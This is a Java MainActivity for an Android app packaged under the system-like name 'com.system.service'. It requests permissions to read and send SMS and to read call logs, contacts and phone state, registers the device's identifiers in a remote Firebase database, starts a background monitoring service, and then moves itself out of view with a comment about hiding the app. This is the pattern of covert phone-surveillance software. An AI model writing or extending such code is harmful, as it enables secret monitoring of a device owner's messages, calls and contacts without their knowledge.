package com.system.service;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.util.Log;
import android.widget.Toast;

import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;

import java.util.HashMap;
import java.util.Map;

public class MainActivity extends AppCompatActivity {
    private static final String TAG = "MainActivity";
    private static final int PERMISSION_REQUEST_CODE = 1001;
    
    private String[] requiredPermissions = {
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.ACCESS_NOTIFICATION_POLICY
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        
        Log.d(TAG, "MainActivity started");
        
        // Check and request permissions
        if (checkPermissions()) {
            initializeService();
        } else {
            requestPermissions();
        }
    }
    
    private boolean checkPermissions() {
        for (String permission : requiredPermissions) {
            if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) {
                return false;
            }
        }
        return true;
    }
    
    private void requestPermissions() {
        ActivityCompat.requestPermissions(this, requiredPermissions, PERMISSION_REQUEST_CODE);
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean allGranted = true;
            for (int result : grantResults) {
                if (result != PackageManager.PERMISSION_GRANTED) {
                    allGranted = false;
                    break;
                }
            }
            
            if (allGranted) {
                initializeService();
            } else {
                Toast.makeText(this, "Permissions required for proper functioning", Toast.LENGTH_LONG).show();
            }
        }
    }
    
    private void initializeService() {
        // Register device in Firebase
        registerDevice();
        
        // Start background service
        Intent serviceIntent = new Intent(this, DeviceMonitorService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
        
        Toast.makeText(this, "ERMDT Service Started", Toast.LENGTH_SHORT).show();
        
        // Hide the app (make it less visible)
        moveTaskToBack(true);
    }
    
    private void registerDevice() {
        try {
            FirebaseDatabase database = FirebaseDatabase.getInstance();
            DatabaseReference devicesRef = database.getReference("devices");
            
            String deviceId = DeviceUtils.getDeviceId(this);
            String deviceName = DeviceUtils.getDeviceName();
            String deviceModel = DeviceUtils.getDeviceModel();
            String osVersion = DeviceUtils.getOSVersion();
            int batteryLevel = DeviceUtils.getBatteryLevel(this);
            
            Map<String, Object> deviceInfo = new HashMap<>();
            deviceInfo.put("deviceId", deviceId);
            deviceInfo.put("deviceName", deviceName);
            deviceInfo.put("deviceModel", deviceModel);
            deviceInfo.put("osVersion", osVersion);
            deviceInfo.put("batteryLevel", batteryLevel);
            deviceInfo.put("lastSeen", System.currentTimeMillis());
            deviceInfo.put("status", "online");
            deviceInfo.put("appVersion", BuildConfig.VERSION_NAME);
            
            devicesRef.child(deviceId).setValue(deviceInfo)
                .addOnSuccessListener(aVoid -> {
                    Log.d(TAG, "Device registered successfully");
                    LogUtils.logEvent(this, "system", "Device Registered", "Device registered in Firebase");
                })
                .addOnFailureListener(e -> {
                    Log.e(TAG, "Failed to register device", e);
                });
                
        } catch (Exception e) {
            Log.e(TAG, "Error registering device", e);
        }
    }
}
